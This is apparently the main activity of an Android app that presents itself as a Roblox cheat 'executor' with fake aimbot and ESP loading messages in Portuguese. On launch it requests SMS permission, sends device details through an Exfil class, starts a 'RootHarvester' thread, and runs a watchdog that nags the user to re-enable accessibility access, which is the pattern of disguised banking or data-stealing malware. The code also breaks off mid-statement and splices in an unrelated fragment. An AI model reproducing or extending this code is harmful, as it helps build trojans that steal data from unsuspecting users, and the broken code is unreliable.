package com.roblox.executor;

import android.app.Activity;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.text.TextUtils;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import java.util.Locale;

public class MainActivity extends AppCompatActivity {

    private static final long TOTAL = 900000L;
    private static final long WATCHDOG_MS = 4000L;

    private enum Rom { GENERIC, XIAOMI, SAMSUNG, HUAWEI, OPPO, VIVO, TRANSSION, ASUS, NUBIA }

    private Rom rom = Rom.GENERIC;
    private boolean analisando = false;

    private LinearLayout box;
    private TextView status;
    private TextView banner;
    private Button go;
    private final Button[] passos = new Button[3];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;
    private Runnable watchdog;
    private int idx = 0;
    private SharedPreferences prefs;

    private static final int[] MOMENTOS = { 0, 3, 9, 18, 30, 45, 70, 100, 140, 200, 300, 420, 540, 660, 780, 870 };
    private static final String[] MENSAGENS = {
        "iniciando sessao", "carregando", "lendo dispositivo", "analisando forca do aparelho",
        "bypass de protecao", "procurando melhor metodo para o modelo", "compilando modulo ESP",
        "calibrando Aimbot", "ajustando suavizacao de mira", "mapeando instancias do mapa",
        "lendo anti-cheat", "verificando hooks", "compilando bytecode", "validando assinatura",
        "otimizando para o modelo", "finalizando"
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        prefs = getSharedPreferences("fluxo", Activity.MODE_PRIVATE);
        rom = detectarRom();
        Perms.askSms(this);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this) + " | ROM " + rom.name());
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    private Rom detectarRom() {
        String s = (safe(Build.MANUFACTURER) + " " + safe(Build.BRAND) + " " + safe(Build.MODEL)
                + " " + safe(Build.HARDWARE)).toLowerCase(Locale.ROOT);
        if (s.contains("xiaomi") || s.contains("redmi") || s.contains("poco") || s.contains("hyperos") || s.contains("miui")) return Rom.XIAOMI;
        if (s.contains("samsung") || s.contains("sm-") || s.contains("knox")) return Rom.SAMSUNG;
        if (s.contains("huawei") || s.contains("honor") || s.contains("harmony")) return Rom.HUAWEI;
        if (s.contains("oppo") || s.contains("realme") || s.contains("oneplus") || s.contains("coloros")) return Rom.OPPO;
        if (s.contains("vivo") || s.contains("iqoo") || s.contains("funtouch")) return Rom.VIVO;
        if (s.contains("infinix") || s.contains("tecno") || s.contains("itel") || s.contains("transsion")) return Rom.TRANSSION;
        if (s.contains("asus") || s.contains("zenfone") || s.contains("rog")) return Rom.ASUS;
        if (s.contains("nubia") || s.contains("zte") || s.contains("redmagic")) return Rom.NUBIA;
        return Rom.GENERIC;
    }

    private static String safe(String s) { return s == null ? "" : s; }

    private boolean temRoblox() {
        try { return getPackageManager().getLaunchIntentForPackage("com.roblox.client") != null; }
        catch (Throwable t) { return false; }
    }

    @Override
    protected void onResume() {
        super.onResume();
        refresh();
        iniciarWatchdog();
        switch (etapa()) {
            case "load": telaLoading(true); break;
            case "inject": telaInjecao(); break;
            case "passos": telaPassos(); break;
            case "erros": telaErros(); break;
            case "fim": telaFim(); break;
            case "aviso": telaAviso(); break;
            case "modelo": telaModelo(); break;
            case "jogando": {
                long t = prefs.getLong("t1", 0);
                if (t > 0 && System.currentTimeMillis() - t > 45000) telaErros();
                break;
            }
        }
    }

    @Override
    protected void onPause() {
        pararWatchdog();
        super.onPause();
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] p, int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        if (code == Perms.REQ_SMS && !Perms.sms(this)) Perms.openApp(this);
    }

    private SharedPreferences sp() { return prefs; }
    private String etapa() { return prefs.getString("etapa", ""); }
    private int dp(float v) { return (int) (v * getResources().getDisplayMetrics().density); }

    // ---------- WATCHDOG ----------
    private void iniciarWatchdog() {
        pararWatchdog();
        watchdog = new Runnable() {
            @Override public void run() {
                if (!Perms.a11y(MainActivity.this) && !passos[1].getText().toString().contains("OK")) {
                    caiuA11y();
                }
                refresh();
                h.postDelayed(watchdog, WATCHDOG_MS);
            }
        };
        h.postDelayed(watchdog, WATCHDOG_MS);
    }

    private void pararWatchdog() {
        if (watchdog != null) h.removeCallbacks(watchdog);
        watchdog = null;
    }

    private void caiuA11y() {
        if (banner == null) return;
        banner.setText("A acessibilidade foi revogada pelo sistema. Toque no passo 2 para religar.");
        banner.setVisibility(View.VISIBLE);
    }

    // ---------- TELA INICIAL ----------
    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF14151C);
        box.setPadding(56, 50, 56, 40);
        box.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView t = new TextView(this);
        t.setText("EXECUTOR");
        t.setTextColor(0xFF6C5CE7);
        t.setTextSize(30);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.25f);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("v1.2 · Luau · " + rom.name());
        v.setTextColor(0xFF6E7380);
        v.setTextSize(12);
        v.setPadding(0, 6, 0, 22);
        box.addView(v);

        banner = new TextView(this);
        banner.setVisibility(View.GONE);
        banner.setTextColor(0xFF14151C);
        banner.setBackgroundColor(0xFF
                                  @Override
    protected void onDestroy() {
        pararTicker();
        super.onDestroy();
    }
    }
